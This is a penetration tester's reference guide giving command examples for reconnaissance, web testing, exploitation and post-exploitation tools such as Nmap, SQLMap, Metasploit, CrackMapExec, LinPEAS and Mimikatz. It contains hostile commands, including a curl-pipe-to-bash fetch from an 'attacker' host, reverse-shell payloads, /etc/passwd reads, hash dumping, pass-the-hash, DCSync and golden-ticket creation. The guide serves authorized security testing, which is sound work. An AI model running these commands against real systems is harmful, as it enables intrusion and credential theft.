# Security Tools Reference Guide

> A practical reference for the most important tools in a penetration tester's arsenal. Each tool includes description, key commands, and common use cases.

---

## Table of Contents

1. [Reconnaissance Tools](#1-reconnaissance-tools)
2. [Web Testing Tools](#2-web-testing-tools)
3. [Exploitation Tools](#3-exploitation-tools)
4. [Post-Exploitation Tools](#4-post-exploitation-tools)

---

## 1. Reconnaissance Tools

### Nmap — Network Scanner

**Description:** The de facto standard for network discovery and security auditing. Nmap uses raw IP packets to determine available hosts, services, OS versions, and vulnerabilities.

**Key Commands:**
```bash
# Basic scan — top 1000 ports with service detection
nmap -sC -sV <target>

# All ports — scan all 65535 TCP ports
nmap -p- <target>

# Fast scan — increase speed with min-rate
nmap -sS -T4 --min-rate 1000 <target>

# UDP scan — top 20 UDP ports
nmap -sU --top-ports 20 <target>

# Script scan — run specific NSE scripts
nmap --script=vuln <target>
nmap --script=smb-vuln* -p 445 <target>
nmap --script=http-enum -p 80 <target>

# OS detection
nmap -O <target>

# Save output in all formats
nmap -sC -sV -oA scan_results <target>

# Scan multiple targets
nmap -sC -sV 10.10.10.0/24

# Exclude specific ports
nmap -p- --exclude-ports 22,80 <target>
```

**Common Use Cases:**
- Initial port discovery on a new target
- Service version identification for exploit research
- Vulnerability scanning with NSE scripts
- Network mapping during internal assessments

---

### Masscan — Mass IP Port Scanner

**Description:** The fastest port scanner available. Masscan can scan the entire internet in under 6 minutes. It's designed for speed, not accuracy.

**Key Commands:**
```bash
# Fast scan of common ports
masscan -p1-65535 --rate=1000 <target/CIDR>

# Scan specific ports at high speed
masscan -p80,443,8080 --rate=10000 10.10.10.0/24

# Output in nmap XML format (for parsing with other tools)
masscan -p1-65535 --rate=1000 <target> -oX masscan_results.xml

# Exclude specific IPs
masscan -p1-65535 --rate=1000 10.10.10.0/24 --excludefile exclude.txt
```

**Common Use Cases:**
- Large network scans where nmap would be too slow
- Quick port discovery before targeted nmap scans
- Internet-wide research

**Workflow:** Masscan for discovery → Nmap for detailed service enumeration on discovered ports.

---

### Amass — Subdomain Enumeration

**Description:** In-depth subdomain enumeration through passive and active techniques. Amass uses DNS, web archives, certificates, and APIs to discover subdomains.

**Key Commands:**
```bash
# Passive enumeration (no DNS resolution)
amass enum -passive -d target.com -o amass_passive.txt

# Active enumeration (with DNS resolution and port scanning)
amass enum -active -d target.com -o amass_active.txt

# Brute force subdomains
amass enum -brute -d target.com -o amass_brute.txt

# Intelligence gathering (metadata, tracking codes)
amass intel -whois -d target.com

# Visualize subdomain relationships
amass viz -d3 -d target.com
```

**Common Use Cases:**
- Subdomain discovery for bug bounty programs
- Attack surface mapping
- Finding forgotten subdomains with vulnerabilities

---

### Subfinder — Fast Subdomain Discovery

**Description:** Fast passive subdomain enumeration tool. Uses multiple online sources and APIs.

**Key Commands:**
```bash
# Basic enumeration
subfinder -d target.com -o subfinder_results.txt

# Verbose output with source information
subfinder -d target.com -v -o subfinder_verbose.txt

# Use all sources (requires API keys)
subfinder -d target.com -all -o subfinder_all.txt

# Recursive enumeration
subfinder -d target.com -recursive -o subfinder_recursive.txt

# Pipe to httpx for live host detection
subfinder -d target.com -silent | httpx -silent -status-code
```

**Common Use Cases:**
- Quick subdomain enumeration
- Complementing Amass results
- Pipeline with httpx for live host detection

---

### httpx — HTTP Prober

**Description:** Fast multi-purpose HTTP toolkit. Probes URLs for live hosts, status codes, titles, technologies, and more.

**Key Commands:**
```bash
# Probe URLs for live hosts
cat subdomains.txt | httpx -silent -status-code -title -tech-detect

# Screenshot live hosts
cat subdomains.txt | httpx -silent -screenshot

# Check for specific response headers
cat subdomains.txt | httpx -silent -status-code -content-length -web-server

# Filter by status code
cat subdomains.txt | httpx -silent -status-code -fc 404,403

# Output as JSON
cat subdomains.txt | httpx -silent -json -o results.json
```

**Common Use Cases:**
- Filtering live hosts from subdomain lists
- Technology detection on discovered hosts
- Status code filtering for interesting endpoints

---

## 2. Web Testing Tools

### Burp Suite — Web Application Testing Platform

**Description:** The industry standard for web application security testing. Burp Suite acts as a proxy, allowing you to intercept, modify, and replay HTTP requests.

**Key Features:**
- **Proxy:** Intercept and modify requests in real-time
- **Repeater:** Manually craft and send requests
- **Intruder:** Automated payload delivery (brute force, fuzzing)
- **Scanner:** Automated vulnerability scanning (Professional only)
- **Decoder:** Encode/decode data (Base64, URL, Hex)
- **Comparer:** Compare two responses

**Workflow:**
1. Configure browser to use Burp as proxy (127.0.0.1:8080)
2. Browse the target application with interception on
3. Analyze each request for interesting parameters
4. Send interesting requests to Repeater for testing
5. Use Intruder for automated fuzzing/brute forcing

**Common Use Cases:**
- Manual web application testing
- Session analysis and manipulation
- Parameter fuzzing
- Authentication testing

---

### SQLMap — SQL Injection Tool

**Description:** Automated SQL injection detection and exploitation tool. Supports all major SQL injection types and database backends.

**Key Commands:**
```bash
# Basic detection
sqlmap -u "http://target/page?id=1" --dbs

# POST data injection
sqlmap -u "http://target/login" --data="username=admin&password=test" --dbs

# Specify injection point with *
sqlmap -u "http://target/page?id=1*&user=admin" --dbs

# With cookie
sqlmap -u "http://target/page?id=1" --cookie="session=abc123" --dbs

# Dump specific database
sqlmap -u "http://target/page?id=1" -D database_name --tables
sqlmap -u "http://target/page?id=1" -D database_name -T table_name --dump

# Get OS shell (MySQL/PostgreSQL with FILE privilege)
sqlmap -u "http://target/page?id=1" --os-shell

# Bypass WAF with tamper scripts
sqlmap -u "http://target/page?id=1" --tamper=space2comment,between --dbs

# Risk and level (more aggressive testing)
sqlmap -u "http://target/page?id=1" --level=5 --risk=3 --dbs

# Read local files (MySQL)
sqlmap -u "http://target/page?id=1" --file-read="/etc/passwd"
```

**Common Use Cases:**
- Automated SQL injection exploitation
- Database enumeration and data extraction
- OS shell via SQL injection
- WAF bypass testing

---

### Nikto — Web Server Scanner

**Description:** Automated web server vulnerability scanner. Checks for dangerous files, outdated software, and server misconfigurations.

**Key Commands:**
```bash
# Basic scan
nikto -h http://target

# Scan specific port
nikto -h target -p 8080

# Scan with authentication
nikto -h http://target -id admin:password

# Scan with specific tuning
nikto -h http://target -Tuning 1234567890
# 1: Interesting files, 2: Misconfiguration, 3: Information disclosure
# 4: XSS/Injection, 5: Remote file retrieval, 6: Denial of service
# 7: Remote file retrieval (server), 8: Command execution
# 9: SQL injection, 0: File upload

# Output to file
nikto -h http://target -o results.html -Format htm
```

**Common Use Cases:**
- Quick initial web server assessment
- Finding known vulnerabilities and misconfigurations
- Identifying default files and credentials

---

### Gobuster — Directory/File Brute Forcer

**Description:** Fast directory and file brute forcing tool written in Go. Supports DNS, directory, and VHOST enumeration.

**Key Commands:**
```bash
# Directory brute forcing
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt

# With file extensions
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt -x php,txt,html,bak

# With threads and cookies
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt -t 50 -c "session=abc123"

# DNS subdomain enumeration
gobuster dns -d target.com -w /usr/share/wordlists/amass/subdomains-top1mil-5000.txt

# Virtual host discovery
gobuster vhost -u http://target -w /usr/share/wordlists/amass/subdomains-top1mil-5000.txt

# Filter by status code
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt -s 200,204,301,302

# Output results
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt -o results.txt
```

**Common Use Cases:**
- Directory and file discovery
- API endpoint enumeration
- Subdomain and vhost discovery

---

### ffuf — Fast Web Fuzzer

**Description:** Extremely fast web fuzzer written in Go. More flexible than Gobuster with advanced filtering options.

**Key Commands:**
```bash
# Directory brute forcing
ffuf -u http://target/FUZZ -w /usr/share/wordlists/dirb/common.txt

# With extensions
ffuf -u http://target/FUZZ -w /usr/share/wordlists/dirb/common.txt -e .php,.txt,.html,.bak

# Filter by response size (hide default responses)
ffuf -u http://target/FUZZ -w /usr/share/wordlists/dirb/common.txt -fs 1234

# Filter by word count
ffuf -u http://target/FUZZ -w /usr/share/wordlists/dirb/common.txt -fw 4567

# Virtual host discovery
ffuf -u http://target -H "Host: FUZZ.target" -w /usr/share/wordlists/amass/subdomains-top1mil-5000.txt

# Parameter fuzzing
ffuf -u http://target/page?FUZZ=value -w /usr/share/wordlists/dirb/common.txt

# Recursive fuzzing
ffuf -u http://target/FUZZ -w /usr/share/wordlists/dirb/common.txt -recursion -recursion-depth 2

# POST data fuzzing
ffuf -u http://target/login -X POST -d "username=admin&password=FUZZ" -w /usr/share/wordlists/rockyou.txt
```

**Common Use Cases:**
- Directory and file discovery with advanced filtering
- Parameter name fuzzing
- Virtual host discovery
- Authentication brute forcing

---

## 3. Exploitation Tools

### Metasploit Framework — Exploitation Framework

**Description:** The world's most used penetration testing framework. Provides a massive database of exploits, payloads, and auxiliary modules.

**Key Commands:**
```bash
# Start Metasploit
msfconsole

# Search for exploits
search <service> <version>
search cve:<CVE_number>
search type:exploit platform:linux <service>

# Use an exploit
use exploit/<path>
show options
set RHOSTS <target>
set LHOST <attacker_ip>
set PAYLOAD <payload>
check          # Verify vulnerability (not all modules support this)
exploit        # Or 'run'

# Common payloads
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set PAYLOAD linux/x64/shell_reverse_tcp
set PAYLOAD windows/x64/shell_reverse_tcp

# Meterpreter post-exploitation
sysinfo
getuid
getsystem       # Attempt privilege escalation
hashdump        # Dump password hashes
upload /local/file /remote/path
download /remote/file /local/path
shell           # Drop to system shell
portfwd add -l 8080 -p 80 -r <internal_ip>  # Port forward

# Database management
workspace -a <name>     # Create workspace
db_nmap -sC -sV <target>   # Nmap scan into database
hosts                   # List discovered hosts
services                # List discovered services
vulns                   # List discovered vulnerabilities
```

**Common Use Cases:**
- Exploiting known vulnerabilities with reliable modules
- Post-exploitation with Meterpreter
- Network pivoting
- Payload generation

---

### SearchSploit — Offline Exploit Database

**Description:** Command-line search tool for Exploit-DB. Allows searching for exploits offline.

**Key Commands:**
```bash
# Search for exploits
searchsploit <service> <version>
searchsploit apache 2.4.49
searchsploit linux kernel 5.4

# Copy exploit to current directory
searchsploit -m <exploit_id>

# Examine exploit code
searchsploit -x <exploit_id>

# Search by CVE
searchsploit --cve CVE-2021-44228

# Exclude PoC (only show exploits)
searchsploit --exclude-poc <service>
```

**Common Use Cases:**
- Finding public exploits for discovered services
- Quick exploit lookup during engagements
- Offline exploit research

---

### CrackMapExec — Network Pivoting & Post-Exploitation

**Description:** A swiss army knife for pentesting networks. Supports SMB, MSSQL, SSH, WinRM, and LDAP.

**Key Commands:**
```bash
# SMB enumeration
crackmapexec smb <target/CIDR> --shares
crackmapexec smb <target> --users
crackmapexec smb <target> --groups
crackmapexec smb <target> --pass-pol
crackmapexec smb <target> --sessions

# Credential testing
crackmapexec smb <target/CIDR> -u admin -p password123
crackmapexec smb <target/CIDR> -u admin -H <ntlm_hash>    # Pass-the-hash

# Command execution
crackmapexec smb <target> -u admin -p password123 -x "whoami"
crackmapexec smb <target> -u admin -p password123 -X "whoami"  # PowerShell

# SMB dumping
crackmapexec smb <target> -u admin -p password123 --sam
crackmapexec smb <target> -u admin -p password123 --lsa

# SSH
crackmapexec ssh <target> -u root -p password123
crackmapexec ssh <target> -u root -p password123 -x "id"

# WinRM
crackmapexec winrm <target> -u admin -p password123
crackmapexec winrm <target> -u admin -p password123 -x "whoami"
```

**Common Use Cases:**
- Network-level credential testing
- SMB share enumeration
- Pass-the-hash attacks
- Lateral movement

---

## 4. Post-Exploitation Tools

### LinPEAS — Linux Privilege Escalation Enumeration

**Description:** Automated Linux privilege escalation enumeration script. Checks for hundreds of known misconfigurations.

**Key Commands:**
```bash
# Run LinPEAS
curl http://attacker/linpeas.sh | bash
# Or:
./linpeas.sh

# Run with specific checks
./linpeas.sh -a     # All checks
./linpeas.sh -s     # Super fast (stealthy)

# Save output
./linpeas.sh | tee linpeas_output.txt

# From memory (no file on disk)
curl http://attacker/linpeas.sh | bash | tee linpeas_output.txt
```

**What LinPEAS checks:**
- SUID/SGID binaries
- Capabilities
- Cron jobs
- Writable files and directories
- Password hashes and credentials
- Kernel exploits
- Network information
- Docker/LXD group membership
- NFS exports
- And 200+ more checks

---

### WinPEAS — Windows Privilege Escalation Enumeration

**Description:** Automated Windows privilege escalation enumeration script. The Windows counterpart to LinPEAS.

**Key Commands:**
```cmd
:: Run WinPEAS
winpeas.exe

:: Run specific categories
winpeas.exe fast
winpeas.exe cmd
winpeas.exe powershell

:: Save output
winpeas.exe > winpeas_output.txt

:: From PowerShell
Import-Module .\winPEAS.ps1
Invoke-WinPEAS
```

**What WinPEAS checks:**
- Service misconfigurations
- Unquoted service paths
- DLL hijacking opportunities
- AlwaysInstallElevated
- Stored credentials
- Token privileges
- UAC configuration
- Kernel exploits
- Auto-run programs
- Scheduled tasks

---

### BloodHound — Active Directory Analysis

**Description:** Graph-based Active Directory analysis tool. Visualizes attack paths and privilege escalation chains in AD environments.

**Key Commands:**
```bash
# Data collection with SharpHound
SharpHound.exe -c all
SharpHound.exe -c Group,LocalAdmin,Session
SharpHound.exe --collectionmethods all --domain corp.local

# Or with BloodHound.py (Python collector)
bloodhound-python -d corp.local -u user -p password -ns <DC_IP> -c all

# Start BloodHound GUI
bloodhound

# Import the ZIP file generated by SharpHound
# Use pre-built queries or write custom Cypher queries
```

**Common Use Cases:**
- Finding shortest path to Domain Admin
- Identifying delegation attack paths
- Mapping group memberships and access
- Finding AS-REP roastable users
- Identifying GPO misconfigurations

---

### Mimikatz — Windows Credential Extraction

**Description:** The most powerful Windows credential extraction tool. Extracts passwords, hashes, PINs, and Kerberos tickets from memory.

**Key Commands:**
```
mimikatz.exe

:: Enable debug privilege
privilege::debug

:: Extract passwords from LSASS memory
sekurlsa::logonpasswords

:: Dump SAM database
lsadump::sam

:: Dump domain credentials (requires Domain Admin or replication rights)
lsadump::dcsync /domain:corp.local /user:Administrator

:: Pass-the-hash
sekurlsa::pth /user:admin /domain:corp.local /ntlm:<hash> /run:cmd.exe

:: Kerberos ticket extraction
kerberos::list
kerberos::tgt

:: Export tickets
kerberos::export

:: Golden ticket creation
kerberos::golden /user:Administrator /domain:corp.local /sid:<domain_sid> /krbtgt:<krbtgt_hash> /ptt
```

**Common Use Cases:**
- Credential extraction from compromised hosts
- Pass-the-hash attacks
- Kerberos ticket manipulation
- DCSync attacks for domain compromise
- Golden/Silver ticket attacks

---

## Tool Selection Guide

| Phase | Primary Tools | Secondary Tools |
|-------|-------------|-----------------|
| Passive Recon | Amass, Subfinder, httpx | theHarvester, Wayback Machine |
| Active Recon | Nmap, Masscan | RustScan, UnicornScan |
| Web Enumeration | Gobuster, ffuf, WhatWeb | Nikto, Dirb, Feroxbuster |
| Web Exploitation | Burp Suite, SQLMap | Commix, XSSer, NoSQLMap |
| Exploitation | Metasploit, SearchSploit | Routersploit, Empire |
| AD Attacks | BloodHound, CrackMapExec | Impacket, Rubeus, Certipy |
| Linux Post-Exp | LinPEAS | Linux Exploit Suggester, PSpy |
| Windows Post-Exp | WinPEAS, Mimikatz | Seatbelt, SharpUp, Rubeus |
| Pivoting | Chisel, Ligolo-ng | SSH tunnels, proxychains |
